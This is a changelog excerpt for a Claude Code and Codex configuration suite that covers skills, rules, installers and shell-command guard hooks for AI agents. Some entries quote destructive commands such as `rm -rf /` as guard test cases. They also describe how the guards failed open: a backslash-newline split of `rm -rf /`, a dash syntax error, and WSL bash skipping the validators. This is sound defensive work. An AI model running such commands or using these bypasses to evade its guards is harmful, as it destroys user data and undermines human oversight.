- The skills whose text does not depend on one tool have one source, a flat `core/skills/<name>/` (#1080, stage 6 of #1074). The 11 project skills and 12 global skills (`doc-index`, `sonar-fix`, `branch-cleanup`, `ci-fix`, `doc-review`, `evidence-pack`, `implement-all-levels`, `issue-create`, `preflight`, `research`, `risk-control`, `traceability`) moved there; the seven skills that direct Claude Code features moved to `adapters/claude/skills/` unchanged. Thirteen of the shared skills and every `reference/` and `scripts/` file are byte for byte the same; in ten `SKILL.md` files 20 lines that named a Claude Code tool, command or path now name the action ("ask the user to choose", "delegate to a subagent", a sibling skill by name). `tools/gen_skills.py` writes `global/skills/_internal/` and `project/.claude/skills/` back as copies, so a Claude Code install has the same skill directories, names and files as before, and it refuses a shared skill nested deeper than one level, a Claude-only reference in a shared `SKILL.md` body and a name used by an adapter skill; `--check` runs in CI. The installers also copy the global skills to `~/.agents/skills/` and the project skills to `.agents/skills/`, where Codex reads them, through the install manifest. A skill with `disable-model-invocation: true` gets `agents/openai.yaml` with `policy.allow_implicit_invocation: false` in the shared copy. The Claude Code copy keeps the `_internal/<name>/` nesting, so the skill alias paths and the `/` menu do not change, and `--codex-only` still writes nothing under `~/.agents`.

- Rules and reference documents have one source, `core/rules/`, and every tool is told when to read which (#1082, stage 8 of #1074). The 21 path-scoped rules of `project/.claude/rules/` moved to `core/rules/<area>/` and the 29 documents of `project/.claude/reference/` to `core/rules/reference/`, each byte for byte the same (compared by blob hash); none was merged or dropped. The four always-on files about Claude Code features (`core/communication.md`, its `.tmpl`, `core/environment.md`, `workflow/session-resume.md`) moved to `adapters/claude/rules/`, as the design document places tool-only files. `tools/gen_rules.py` writes `project/.claude/rules/` and `project/.claude/reference/` back as copies, so Claude Code still loads each rule by its `paths:` and a project install gets the same files as before (a type 3 install of the tree before and after compared with `diff -r`), and it writes the section Rules Read on Demand of the project instructions from the same `paths:`: one row per rule with its file and patterns, so a tool without path triggers, Codex CLI among them, reads the file when the work matches. CI runs it with `--check`, and `tests/scripts/test_gen_rules.py` (16 cases) fails when a rule has no row. The frontmatter stays in the shared files; `docs/design/tool-neutral-layout.md` (Stage 8 Results) gives the reason. The list of reference documents moved from `project/CLAUDE.md` to the project instructions, which grow from about 5 KB to 11.4 KB (Codex stops at 32 KiB) while `project/CLAUDE.md` shrinks from 2.2 KB to 1.5 KB; two pointers in the instructions now name `.agents/rules/reference/`. The installers copy `core/rules/` to `~/.agents/rules/` and to a project's `.agents/rules/` beside the instructions through `scripts/lib/shared-rules.{sh,ps1}`, `scripts/init-project.*` copies it with every profile because the table names every rule, and `verify` compares both. The `~/.agents` install now removes an unedited file that the source no longer has; a file the user edited stays. `reference-map.yml` names `core/rules/` as the canonical source. Run with Claude Code 2.1.335 in print mode with an `InstructionsLoaded` hook: the same 9 files load at the start of a session before and after, and none of the 50 files under `.agents/rules/`. Not run: a rule loading by its `paths:` when a file is touched (the files and their frontmatter are unchanged), Codex reading the table, native Windows. The rule texts still name `.claude/...` paths, because they were moved unchanged. (#1082)

- The always-on rules have one source, and each tool's entry file is built from it. `core/instructions/global.md.tmpl` holds the tool-neutral global rules (the invariants and the commit, issue and PR settings with the content-language table) and `core/instructions/project.md.tmpl` the project rules (principles, environment, code and document language, commit format, branching strategy); both are templates because the content-language wording is rendered at install time, and the English renderings `global.md`, `project.md` and `project/AGENTS.md` are kept beside them and checked by `test-language-policy-drift.sh`. A global install renders the global text to `~/.agents/instructions.md`, and `~/.claude/CLAUDE.md` imports it with `@~/.agents/instructions.md` and keeps what only Claude Code needs (the `gh` sandbox rule, routing, skill aliases). A project install writes `AGENTS.md`, and the project `CLAUDE.md` imports it with `@AGENTS.md`, because Claude Code reads `AGENTS.md` by itself only when no `CLAUDE.md` exists; a project `CLAUDE.md` the user wrote is kept, and the installer prints the import line when it is missing. The Codex target (`--codex`) places the same global text at `~/.codex/AGENTS.md`, since Codex expands no import and reads no global file outside `~/.codex`; an `AGENTS.md` the installer did not write is kept and the text goes to `AGENTS.md.claude-config` beside it. `--codex-only` does not write `~/.agents`. `project/.claude/rules/core/principles.md`, `workflow/branching-strategy.md` and `workflow/git-commit-format.md` are removed; `communication.md`, `environment.md` and `global/commit-settings.md` keep only their Claude Code parts (conversation language, command construction, the `settings.json` attribution setting), and `session-resume.md` stays as it is. No rule was dropped: every rule line of the old files is in the new ones, and four sentences were reworded where they named a file that moved. Two things load differently: the commit format rule was scoped by `paths` and now loads from the start of a session, and the `minimal` profile of `init-project` now gets the branching and commit rules through `AGENTS.md`. `tests/scripts/test-shared-instructions.sh` (31 cases, run by `validate-hooks.yml`) fails when the text Codex would load exceeds 32 KiB (it is about 2.5 KB global and 5 KB project), when `project/CLAUDE.md` lacks `@AGENTS.md`, and covers the installed files in a scratch home; `test-install-codex.{sh,ps1}` gained the `AGENTS.md` cases. Existing tests changed only where a path moved: `test-language-policy-drift.sh` compares the new pairs, `test-verify-sync.{sh,ps1}` and `test-bootstrap-policy-render.{sh,ps1}` look at `~/.agents/instructions.md` and `AGENTS.md` instead of `commit-settings.md`, and three install fixtures copy the new library and templates. Run with Claude Code 2.1.335 in a scratch home, with an `InstructionsLoaded` hook: both imports loaded as includes without an approval dialog; the session ended at the sign-in check, so no model was called. Not run: Codex loading `~/.codex/AGENTS.md`, the `@~/` import on Windows, a Cowork session. A consumer that mounts only `~/.claude` (claude-docker) does not see `~/.agents/instructions.md`; `docs/CLAUDE_DOCKER_CONTRACT.md` records it. `docs/guides/STRUCTURE.md`, `STRUCTURE.ko.md`, `INSTALLATION.md`, `INSTALLATION.ko.md`, `CODEX.md`, `QUICKSTART.md`, `docs/CUSTOM_EXTENSIONS.md`, `docs/content-language-policy.md` and `docs/design/tool-neutral-layout.md` (Stage 5 Results) are updated. (#1079)

- The rules of the four command guards moved out of the Claude Code hooks into `core/guards/`, and `global/hooks/` is gone: `dangerous-command-guard.{sh,ps1}`, `merge-gate-guard.{sh,ps1}`, `bash-sensitive-read-guard.ps1` and `shell-env-secret-guard.ps1` are now core guards that take a command string, not a hook payload, and give one verdict, allow, block or ask, with a reason; `tokenize-shell.sh` and `timeout-wrapper.sh` moved with them to `core/guards/lib/`. A Claude Code entry of the same name in `adapters/claude/hooks/` reads the payload, sources (bash) or dot-sources (PowerShell) its core guard into its own process, so no new process starts, and answers in Claude Code's JSON; the decision log `dangerous-command-guard.log` stays with the entry. The Claude-only hooks (`memory-*`, `prune-permission-rules`, the two dispatchers) and `lib/CommonHelpers.psm1` moved to `adapters/claude/hooks/` with `git mv`. `global/hooks/` was replaced rather than kept as the Claude adapter, because the epic's target tree puts the Claude-only hooks under `adapters/claude/` and a second hooks directory would have to be kept in step with it. The rule code is unchanged except that it sits indented inside one function per guard and ends by calling a verdict function its caller defines, where it wrote the JSON itself before; the deny and ask reasons and the log format are unchanged; the one other change to a moved file is the repository fallback path to the memory validators in `memory-write-guard.{sh,ps1}`, which gains one `..` for the deeper directory. Installed paths do not change: the entries still go to `~/.claude/hooks/`, the core guards go to the new `~/.claude/hooks/guards/`, and the two libraries stay in `~/.claude/hooks/lib/`, which a core guard reads when no `lib/` sits beside it; `global/settings.json` and `settings.windows.json` are not touched, and a reinstall registers the same hook commands. Without its core guard an entry of `dangerous-command-guard`, `bash-sensitive-read-guard` or `shell-env-secret-guard` denies, and one of `merge-gate-guard` allows with a note that the gate did not run, as on a `gh` error. Run directly, a core guard is a CLI: `bash core/guards/dangerous-command-guard.sh '<command>' [<cwd>]` or `pwsh -File core/guards/<guard>.ps1 '<command>'` exits 0 for allow (a note, if any, on stdout), 2 for block and 3 for ask, with a non-empty reason on stderr for 2 and 3; a missing argument, an error or an end without a verdict exits 2 with a reason, because on Codex an exit 2 with empty stderr does not block (#1076). `tests/hooks/test-core-guards.sh` and `.ps1`, swept by the hook runners, cover each guard's verdicts and exit codes, a non-empty reason on every block and ask, that the CLI reason equals the hook's, the `<cwd>` argument, the installed layout and an entry without its core guard. The installers, `bootstrap.{sh,ps1}`, `verify.{sh,ps1}`, `gen-hooks-md.sh`, the hook workflows and the path-only parts of the tests follow the new layout; `HOOKS.md` was regenerated and has a Core guards section. Run on macOS with bash 3.2, dash and pwsh 7.7.0, before and after the change: `tests/hooks/test-runner.sh` 1760 passed before, 1780 after (the 20 new cases); `test-runner.ps1` 935 before, 955 after; the golden table, `hook-json-escape*`, `gen-hooks-md.sh --check` and every `tests/scripts/test-*` suite give the same result as before; an install with `install.sh --type 1 --yes` into an empty home and over a home installed from the base commit registers identical hooks, and `verify.sh` reports no difference. `test-check-skill-drift.sh`, `tests/memory/run-sync-tests.sh` and `run-validation-tests.sh` fail on the base commit as well and were left alone. Not run: Windows (the `.ps1` guards ran under pwsh on macOS only), shellcheck, which is not installed here and runs in CI, and claude-docker; that its bootstrap copies `hooks/guards/` was read from its source, not run. (#1077)

- The `harness` skill now bounds a review loop by what may be verified again, where it only set a retry count. The one guard was a line under Producer-Reviewer, "Set a maximum retry count (2-3)". A count limits how often a reviewer runs; it does not stop an orchestrator from re-running checks on a tree that has not changed, or a recheck from turning into a second full review, so a loop could stay inside its count while the deliverable stayed the same. The new reference `global/skills/_internal/harness/reference/verification-contract.md` sets the rules: an evidence ledger, in which every check result names its command, the paths it covers and the tree state it ran on (commit plus a digest of the working tree), so that a check is re-run only when a covered file changed and a worker's recorded run counts as evidence; checks matched to the change, with the full set run once per unit, immediately before the commit; a round budget of one full review and one narrow recheck, a further round being the user's decision; a severity scope, in which a finding blocks only when it cites an invariant of the unit's contract or a regression against the named baseline, and everything else is recorded as a known boundary; a conflict rule, under which the orchestrator decides between two contradicting findings and states the decision in the next brief; a stop signal after two consecutive rounds without a change in outcome; and the first-review and recheck brief templates, the second of which asks neither for a second look at what passed nor for new exploration. It also says that the most expensive model fits the verifier role better than the orchestrator role. `agent-design-patterns.md` links to the contract from Producer-Reviewer, Generator-Evaluator and Supervisor and gains a section on model placement by role; `orchestrator-template.md` carries a verification block in the agent team and sub-agent templates; `qa-agent-guide.md`, `long-running-harness-guide.md`, `team-examples.md`, the `harness` skill and `fleet-orchestrator` refer to it; and `_shared/invariants.md` holds the round budget and the stop signal. This is guidance carried by templates: no hook reads the ledger or blocks a tool call, and `HOOKS.md` and `ENFORCEMENT.md` say so. `tests/scripts/test-verification-contract.sh`, run by `validate-skills.yml`, fails when a file of the `harness` skill or the `fleet-orchestrator` skill mentions a review loop without naming the contract, or when the contract loses a section or a brief template. The contract has not been run in a pipeline yet. `reference-map.yml` and `skill-drift-contract.yml` list mirrored pairs, and the new reference has no mirror, so it is not registered there. (#1057)

- MCP tool schemas are now always deferred behind tool search. `env.ENABLE_TOOL_SEARCH` in `global/settings.json` and `global/settings.windows.json` changes from `auto:10` to `true`. With `auto:10` the schemas are deferred only once they exceed 10% of the context window, a threshold a large-context model rarely reaches, so every schema of a connected MCP server stayed resident in each session. On the measuring machine one server that no session in a 50-session window called kept about 50 tool schemas resident, an estimated 11k tokens per session (characters / 4, not measured with `/context`). The tools stay callable; a schema is fetched on first use. An installed `~/.claude/settings.json` keeps its own value until it is reinstalled or edited.

- `Bash(python -I:*)` is allowed in `global/settings.json` and `global/settings.windows.json`, and `PowerShell(python -I:*)` in `global/settings.windows.json`, so a Python script run in isolated mode, which ignores the `PYTHON*` variables and puts neither the script's directory nor the current directory on its import path, runs without a permission prompt. `tests/scripts/test-windows-settings-parity.sh` expects the new PowerShell entry. (#1070)

- On Windows a Bash call starts `pwsh` only when a guard rule could match it. The `Bash` handler in `global/settings.windows.json` now sources `bash-guard-dispatcher.sh`, the new first stage of the Bash dispatcher, into the Git Bash process Claude Code already starts for every hook command. With builtins only, it matches the command against the words the four guards' rules name, the secret file names and any `$` or backtick, after undoing line continuations, backslashes and quotes inside a word. A match goes to `bash-guard-dispatcher.ps1` as before, and so does an empty or unreadable payload, one over 8 KiB and one in an unexpected layout; every other call gets the same plain `allow` from that one process. The guards, their rules and their decisions are unchanged. In one print-mode session of 12 Bash calls on Claude Code 2.1.330, the nine calls the first stage answered took a median of 40 ms and the three it handed on 589 to 683 ms, while the dispatcher registered on its own took a median of 641 ms for the same twelve. On the measuring machine the first stage answers 5,052 of 7,746 recorded Bash commands (65%) itself; the real guards allowed all 5,052 without a note, and all 411 commands the guards had denied, asked about or warned on since 2026-07-03 go to the guards. The stage is not an `if` rule: on 2.1.330 an `if` holds one rule, which cannot name two words, two handlers that share a command both run when both match, and a command with an unresolved `$VAR`, a `$(...)` or a backtick starts every `if` handler, so one rule per guard word would have started one `pwsh` per rule at once. `tests/hooks/test-bash-guard-dispatcher.sh` covers the stage, and `test-dangerous-command-guard.sh` and `test-bash-sensitive-read-guard.ps1` put each of their deny and ask cases to it, so a guard rule whose word the stage does not know fails CI. In a Linux container that mounts a Windows `~/.claude`, claude-docker passes the bash-native command through and there is no `pwsh`: the stage then runs `dangerous-command-guard.sh` and `merge-gate-guard.sh` itself, where before the rewritten command named a script that did not exist and no Bash guard ran. That path was then run in a Linux container, through claude-docker's bootstrap module (#1049): it holds when the hook command is run by bash, and fails where it is run by `sh -c` and `/bin/sh` is dash, which is how the hooks reference says Linux runs a hook command and what the Debian-based claude-docker image has. There the stage stopped at a syntax error and no Bash guard ran, as before this change; #1054, under Fixed, closes that. (#1041)

### Removed

- The `SessionStart` hook in `project/.claude/settings.json`, which exported `TZ=Asia/Seoul` into the Bash tool; the project profile now registers no hook. On Windows the Bash tool runs in Git Bash, and Git for Windows ships no zoneinfo database, so the zone name could not be resolved and the tool reported UTC: on a machine set to KST, with Claude Code 2.1.330 and Git for Windows 2.54.0, `date '+%F %T %Z %z'` printed `13:19:53 GMT +0000` with the hook and `22:19:53 +0900` with `TZ` unset. On a host with zoneinfo the hook forced Seoul time whatever the host or container was set to. The Bash tool now uses the time zone of the machine; a container that needs another zone sets `TZ` in its own environment. `core/environment.md` still names the working time zone for the model. A reinstall replaces the project `settings.json` unless it was edited locally, and a session started before that keeps the export until it ends. The installers, `verify` and the structure guides call that file permission settings instead of hook settings. (#1040)

### Fixed

- `adapters/claude/hooks/edit-guard-dispatcher.sh` is new: the POSIX twin of `edit-guard-dispatcher.ps1`, with the same routing table (`memory-write-guard` for Edit and Write on a `memory-shared` path) and the same decisions (a deny or ask from the guard becomes a deny naming it; unreadable input, a missing guard and a guard with no decision allow with a note). claude-docker rewrites the Windows file-channel command `pwsh -NoProfile -File ~/.claude/hooks/edit-guard-dispatcher.ps1` into the `.sh` of the same name when it mounts a Windows `~/.claude` into a Linux container; that `.sh` did not exist, so the container reported a missing hook script and no file-channel guard ran, and every Windows install printed a hook pairing warning for it. This was read from claude-docker's `scripts/lib/bootstrap-claude.sh`, not run in a container. POSIX installs register `memory-write-guard.sh` directly and do not use the new file. `tests/hooks/test-edit-guard-dispatcher.sh` (15 cases) applies the claude-docker rewrite to the Windows registration and checks that it names an executable script, compares the two routing tables, and runs routing, decision merge and the fail-open cases against a stub guard and once beside the real one. `scripts/gen-hooks-md.sh` tells a dispatcher stage (Windows settings name the `.sh` itself, #1041) from a dispatcher twin; both stay out of the hook counts. `HOOKS.md`, `docs/CLAUDE_DOCKER_CONTRACT.md` and `docs/hooks-ownership.md` are updated. (#1114)

- `scripts/backup.sh` and `scripts/backup.ps1`: replacing the stored backup copies the backed-up files over the same paths in `global/`, `project/` and `enterprise/` and deletes nothing. Before, the step swapped each directory for the backup, so a replace removed repository sources the backup does not hold (`global/skills/`, `global/.claudeignore`, `project/AGENTS.md`), a global-only replace ended with exit 1 in `backup.sh` on the empty project backup, a project backup did not store `.claude/` (the `project/*` glob in `backup.sh`, a listing without `-Force` in `backup.ps1`), and a run that backed up no enterprise file reported "Enterprise" as updated and removed `enterprise/CLAUDE.md`, because the empty `rules/` directory made beforehand counted as content. The files a backup holds are `global/{CLAUDE.md, conversation-language.md, git-identity.md, token-management.md, settings.json}`, `project/CLAUDE.md`, `project/.claude/{settings.json, rules/, reference/, skills/, commands/, agents/}` and `enterprise/{CLAUDE.md, rules/}`. A stored file the backup does not hold stays, also a rule the project has since deleted. A step whose backup holds no file is skipped and reports nothing. `tests/scripts/test-backup-hooks.{sh,ps1}` grow from 9 to 30 cases each and check the exit code of the replace run again; the two checks of `tests/scripts/test-installer-robustness.sh` that looked for the staging names now check that the replace step deletes or renames no stored directory. Left as it is: from a clone outside the paths `safe_rm_rf` allows, the run still ends with exit 1 after the copy because the timestamped backup is not removed. (#1091)

- `scripts/backup.sh` and `scripts/backup.ps1` no longer copy the installed `~/.claude/hooks/*.sh` into `global/hooks/` of the repository. Since #1077 the hook sources are `adapters/claude/hooks/` and `core/guards/` and nothing reads `global/hooks/`, so a backup created a directory that the installer ignores, and an edit to an installed hook landed there without a message. Hook scripts are repository sources, not user data: when `~/.claude/hooks/` exists the backup now prints that hook scripts are not backed up, that `verify` reports an edited installed hook, and that the edit belongs in the source file. The summary no longer lists a `hooks/` entry. `docs/hooks-ownership.md` and `docs/install.md` describe this. `tests/scripts/test-backup-hooks.sh` and `.ps1`, run by `validate-hooks.yml`, run each backup script in a scratch copy with a scratch home and check that no hooks directory and no hook script appear in the backup, with the timestamped backup kept and with the stored backup replaced, that the notice is printed, and that it is not printed for a home without hooks. The replace step still fails on a global-only backup and replaces `global/` as a whole; that is #1091 and is not changed here. (#1089)

- Two lines still described the CI wait as a 30-second monitor loop, after `pr-work` had moved to one `gh pr checks --watch` call: step 5 of the `ci-fix` skill ("Reuse the `pr-work` CI monitor loop") and the single-PR bind point under "Reanchoring Loop Invariants" in the `pr-work` skill ("every N poll cycles of the 30-second monitor loop"). Either could be read as an instruction to poll, and each poll is a request that reads the whole context again. Both now name the single watch call, and the `pr-work` bind point counts fix-and-wait rounds. `fleet-orchestrator` still polls and is not changed. (#1072)

- Shipped skill and rule text referred to other shipped files through paths that resolve only inside this repository (`global/skills/...`, `hooks/lib/...`). After installation those files live under `~/.claude/`, so the references pointed nowhere. Prose references in `global/skills/**/*.md`, `project/.claude/rules/workflow/session-resume.md` and `project/.claude/rules/compliance/README.md` now use the installed form; the pre-push command in the `preflight` skill keeps its repository path because it runs inside this repository. The `implement-all-levels` skill no longer links to `../project/.claude/reference/coding/implementation-standards.md`, which left the installed skill directory. The background build steps in the `issue-work` skill and in `pr-work/reference/build-verification.md` no longer poll with `TaskOutput`: the harness reports when a background command exits. `global/conversation-language.md.tmpl` said tool executions must be in the agent language, which a literal reading applies to commit messages and PR bodies; it now sets the language of the conversation, reasoning and subagent prompts, and leaves text kept through a tool call to the artifact-language policy. The PR URL line in `issue-work` loses its emphasis marker (#1068).

- `scripts/verify.ps1` and `scripts/verify.sh` did not compare the `env` block of `settings.json`, so a deployed value one release behind the profile read as in sync. The installers keep the profile's value for every `env` key the profile names and carry over only the keys it lacks, which makes those values the repo's: #1058 changed `ENABLE_TOOL_SEARCH` from `auto:10` to `true`, and on a machine installed before it verify had no check that could report the deployed `auto:10`. Both scripts now compare each `env` key of the profile with the deployed value and report a different or missing one as `DIFF: settings.json (hooks + permissions) -- env`. A key only the deployed file has is machine-local and is not compared, which covers the `CLAUDE_CONTENT_LANGUAGE` the installer writes for a non-english policy, since no profile names it. A retired key left in a deployed file is not reported either, as before. `tests/scripts/test-verify-sync.sh` and `.ps1` cover a stale value, a missing key and a machine-local key. (#1062)

- `scripts/verify.ps1` and `scripts/verify.sh` reported `DIFF: settings.json (hooks + permissions) -- hooks` for a deployed `settings.json` whose only difference from the profile was a missing `_note` key beside a matcher. The note documents the profile and registers nothing, and a deployed file loses it when it is rewritten after the install: on the reporting machine an install that verified clean failed this check five days later with every matcher, command and timeout unchanged. Which writer drops the key was not established. Both scripts now leave `_note` out of the hooks comparison at every depth; a changed command, matcher, timeout or handler order is still reported. `tests/scripts/test-verify-sync.sh` and `.ps1` cover both cases. (#1063)

- A reinstall no longer puts a removed `CLAUDE.local.md` back into a project. `scripts/install.ps1` asked `Create personal CLAUDE.local.md?` with a default of `y` and read no variable, so an unattended run, where the question reads end of file, wrote the template into every project that did not have the file; `scripts/install.sh --yes` did the same unless `CREATE_LOCAL` was set. Once it exists the file is loaded into every session of that project. Both installers now default to `n` where the project already has `.claude/.install-manifest.json`, which marks a reinstall, and keep `y` for a first install; `install.ps1` reads `CREATE_LOCAL=y|n` as `install.sh` does. An existing `CLAUDE.local.md` is left alone as before. `docs/install.md` names the variable. `tests/scripts/test-install-local-claude.ps1`, run by the Windows job, and new cases in `tests/scripts/test-install-deploys-memory-scripts.sh` cover a first install, a reinstall and both values of the variable. (#1064)

- `scripts/verify.sh` reported a correct install as `DIFF: settings.json (hooks + permissions) -- hooks` where the default temp directory was not writable, as in a sandbox that allows writes under `$TMPDIR` only. `drop_memory_hooks_unless_synced` in `scripts/install-manifest.sh` created its temp file with a bare `mktemp` and returned 0 when that failed, so `verify.sh` compared the install with a profile that still held the memory hooks. On macOS a bare `mktemp`, and `mktemp -t` as well, uses `/var/folders/<..>/T/` even when `TMPDIR` is set; only a template spelled out under `${TMPDIR:-/tmp}` follows it. Every temp file of `install.sh`, `install-manifest.sh`, `verify.sh` and `bootstrap.sh` now goes through such a template, most of them through the new `manifest_mktemp`. A helper that still cannot create one fails with a message on stderr and leaves its target as it is: `drop_memory_hooks_unless_synced` and `merge_local_settings_keys` return 1, where they returned 0 and so kept the memory hooks registered or published `settings.json` without the machine-local keys (#915); `update_claude_settings_json` returns 2, apart from the 1 that means there is no `jq`, and no longer moves an empty result over the file when `jq` or the temp file fails; `guarded_template_copy` returns 2, apart from the 1 that means the local file was kept. Both installers read those statuses before the output goes through a pipe and stop before `settings.json` is published. `verify.sh` reports the failure as `FAIL: ... could not build the expected profile` with the reason, and a template it cannot render as `FAIL: ... could not render the template`, and `verify.ps1` does the same where its copy of the profile cannot be written, where it compared with the unfiltered profile. `install-manifest.ps1` filters the file in place and has no such fallback. The suites put a `mktemp` stand-in first on `PATH` (`tests/scripts/lib/mktemp-sandbox-shim.sh`) that fails a bare call and a `-t` call, passes a template under `$TMPDIR` on, and can refuse every call: `test-install-manifest-helpers.sh`, `test-verify-sync.sh` and `test-install-atomic-deploy.sh` cover both cases. In the sandbox where this was found, `verify.sh` now reports `SYNC` for that line. The `verify.ps1` change was not run locally. Other scripts that still call a bare `mktemp` (hooks, memory scripts, `gen-hooks-md.sh` and others) are not changed. (#1056)
- `bash-guard-dispatcher.sh`, the first stage of the Windows Bash dispatcher, gave no decision when a shell other than bash sourced it. The registered command, `. ~/.claude/hooks/bash-guard-dispatcher.sh`, sources a bash script into the shell that runs the hook, and the hooks reference says that on Linux and macOS a hook command is passed to `sh -c`. Where `/bin/sh` is dash the file stopped at its first bash-only construct with `Syntax error: redirection unexpected`, which is a non-blocking hook error, so every Bash call went ahead unguarded. That reaches a Linux host or container that uses a `settings.json` deployed by the Windows installer, the case #1041 set out to cover; a POSIX install registers the guards directly and never sources the file. The stage now starts with a test in POSIX sh: a shell that is not bash re-executes `~/.claude/hooks/bash-guard-dispatcher.sh` under bash, with the payload still on standard input. Under bash, Git Bash included, it is one test of a variable and starts no process. A host without `bash` on `PATH` still gets no decision. Run by the dash of macOS with `pwsh` hidden, the registered command now gives the decisions of `bash -c`: `ls -la` allow, `rm -rf /` deny, `git stash clear` ask, `git push origin main` deny. `tests/hooks/test-bash-guard-dispatcher.sh` sources the stage from `dash` where there is one. Not repeated in a Linux container, and Claude Code was not run on Linux, so which shell it uses for a hook command there is still taken from the reference. (#1054)
- The generated hook catalog in `HOOKS.md` counted `bash-guard-dispatcher.sh`, the first stage of the Windows Bash dispatcher (#1041), as a bash hook with a PowerShell counterpart: its total read "7 bash hooks, 7 with PowerShell counterparts", while `COMPATIBILITY.md` and the parity audit leave `*-dispatcher.*` out and count 6 of 6. `scripts/gen-hooks-md.sh` now leaves a dispatcher out of the total too, lists it as a "dispatcher stage" in the index, and says in its detail row that the `.ps1` of the same name is the next stage of the same dispatcher, not a counterpart. The catalog also showed "(no summary)" for that file, because the summary line in its header began like a structured field; the line is reworded. The parity job of `validate-hooks-doc.yml` checks that the catalog total equals the audit's count. (#1048)
- The `memory-review` skill took its two timestamps with `TZ=Asia/Seoul date`: the `last-verified` date and the stamp in the reason of a quarantine. A host without a zoneinfo database cannot resolve a zone name and answers in UTC without an error, as the project `TZ` hook did before #1040 removed it. In Git Bash for Windows, at 06:43 KST on 2026-11-22, `TZ=Asia/Seoul date` printed `2026-11-21 21:43 +0000`, so between 00:00 and 09:00 KST `last-verified` got yesterday's date there. Both commands now use `TZ=KST-9`, the POSIX form of the zone, which needs no database: it printed `06:43 +0900` there and on Linux. The skill itself was not run for this; the commands were. (#1047)
- Under Git Bash for Windows with a native `jq`, the `.sh` hooks misread a value that holds a newline. Such a `jq` writes its output in text mode, so every newline inside a value arrives as CR LF. `dangerous-command-guard.sh` then saw a backslash-newline as backslash, CR, newline, which is no continuation, and allowed `rm \<newline>-rf /` and `git push origin \<newline>main` as two harmless halves; `memory-write-guard.sh` found a multi-line `old_string` nowhere in the file and validated the unchanged file in place of the edit. Those two and `merge-gate-guard.sh` now undo exactly that translation when `OSTYPE` is `msys*` or `cygwin*`, and leave a value as it is elsewhere. No profile runs the `.sh` guards there, since Windows registers the PowerShell guards, so this reaches a guard wired under Git Bash by hand and the suites run on a Windows machine. The guard suites carry the cases on every platform, with a stand-in `jq` that writes CR LF where the real one does not. Three test-side causes of the same kind are fixed with it: suites that read hook names from `jq -r` line by line got names ending in a CR and ran no hook (`test-bash-channel-minimal.sh`, `test-file-channel-minimal.sh`, `test-install-manifest-helpers.sh`); payloads built with `jq --arg` had their paths rewritten to Windows paths by Git Bash, which put every memory file outside the memory root (`test-memory-write-guard.sh`, `test-file-channel-minimal.sh`); and `ln -s` copies there instead of linking, so the link cases could not hold, `test-dangerous-command-guard.sh` copied all of `/usr` (192 MB where this was measured) and set out to copy the home directory, and `test-memory-write-guard.sh` left its copy behind in the temp directory. The link cases are now skipped with a note where `ln -s` makes no link, and the large links are not attempted. (#1046)
- `memory-write-guard.ps1` validated nothing on a Windows machine with WSL installed, and said nothing. It ran the validators with the first `bash` on PATH, which in a PowerShell process there is `C:\Windows\System32\bash.exe`, the WSL launcher. That launcher cannot open a Windows path, so `validate.sh`, `secret-check.sh` and `injection-check.sh` each ended with 127, and the guard, which blocked only on 1 and 2 and warned only on 3, answered with a plain allow. On such a machine `tests/hooks/test-memory-write-guard.ps1` failed 7 of 16 checks: the six deny cases got an allow and the injection warning lost its note. The guard now takes the bash that ships with git, then any `bash` on PATH that is not a WSL launcher. On both ports a validator that ends with a code it does not define (126 or 127 from the shell, 64 for a usage error, a crash) no longer counts as passed: the write is still allowed, as #521 prescribes for the guard's own failures, but the allow names the check that did not run, and so does the reason of a denial from a check that did run. The suites run stub validators for those cases, and the PowerShell suite puts a `bash` that always exits 127 first on PATH. The guard is registered only where memory sync is set up. (#1045)
- `shell-env-secret-guard.ps1` no longer writes a log line for every Bash call it allows. It logged each allowed command in full to `~/.claude/logs/shell-env-secret-guard.log`, which nothing rotates: on the measuring machine the file held 113,149 lines and 42.1 MB since 2026-07-03, of which 6 were `deny` and 16 `allow-warn`. `deny` and `allow-warn` decisions are logged as before, as `dangerous-command-guard` has logged only `deny` and `ask` since #964. The installers do not manage `~/.claude/logs`: an existing `shell-env-secret-guard.log`, and a `dangerous-command-guard.log` that still holds allow lines from before #964, can be deleted by hand. (#1040)

## 1.17.0 - 2026-11-17

Tracks: `suite` 1.17.0, `hooks` 3.0.0 (the four hook registrations
removed below) and `plugin` 2.4.0 (the `analyst` agent in
`plugin/agents/`); `plugin-lite` 1.1.0 and `settings-schema` 1.17.1 are
unchanged.

### Added

- `scripts/token-audit/token_audit.py` measures where tokens go, from the Claude Code transcripts under `~/.claude/projects/`. For main, subagent and workflow transcripts it reports tokens by kind, first-request size, context-size buckets, tool-result residency (characters times the later requests before a compaction), path-triggered rule injections and files that sibling subagents read again. Usage is counted once per request ID, so a resumed session's copied history is not counted twice. The output is aggregates only, with no prompt, tool result, file content or task description; `docs/TOKEN_OPTIMIZATION.md` describes the metrics. (#999)
- An `analyst` agent in `project/.claude/agents/` and `plugin/agents/` takes analysis, investigation and cross-checking work that would otherwise go to `general-purpose`. It runs on opus and gets ten tools: Read, Grep, Glob, Bash, PowerShell, Edit, Write, WebFetch, WebSearch and SendMessage. It cannot start other agents. It writes detailed results to a file and returns the path with a short summary, and when the caller hands it a line range of a shared document it reads only that range. It declares no `applies_to` or `keywords`, so fleet-orchestrator Top-K routing never selects it. In print-mode sessions on Claude Code 2.1.318, an `analyst` subagent received 11 tool definitions (30,296 characters) where `general-purpose` received 23 (63,166 to 63,170 characters), and its first request was 16,177 tokens instead of 33,847 to 33,851 for the same one-word task. (#1001)
- `token_audit.py` takes `--session` (repeatable) to count only the named sessions with their subagents and workflows. Its compaction report adds `by_cause`, which splits automatic compactions into `idle` and `threshold` by a gap of 30 minutes or more from the last response, and `rereads`, the Reads of a file range that was read before a compaction and not written since, per transcript kind. In 30 days on the measuring machine, 37 of 54 automatic compactions were idle compactions, which the `auto` trigger count did not tell apart. The existing report keys are unchanged. (#1004)
- `docs/TOKEN_OPTIMIZATION.md` has an "Auto-Compact Window" section on setting a lower window for one launch with `claude --autocompact <size>`. It names what overrides the flag, says that the in-session `/autocompact` saves the window for the model and so reaches later sessions, and that idle compaction has its own threshold. The profiles keep the default, about 967K tokens on a 1M-token model: the #1004 trial of a 500k window on code implementation did not run, so there is no measurement of what an earlier compaction loses. (#1004)

### Changed

- `cleanupPeriodDays` is 90 instead of 30 in `global/settings.json` and `global/settings.windows.json`, so transcripts cover enough time to compare a window before a configuration change with one after it. The installer takes this key from the profile, so a reinstall sets 90 days on every machine, and a value changed by hand is replaced. Transcripts take more disk: 30 days took about 1.3 GB on the machine where this was measured. (#999)
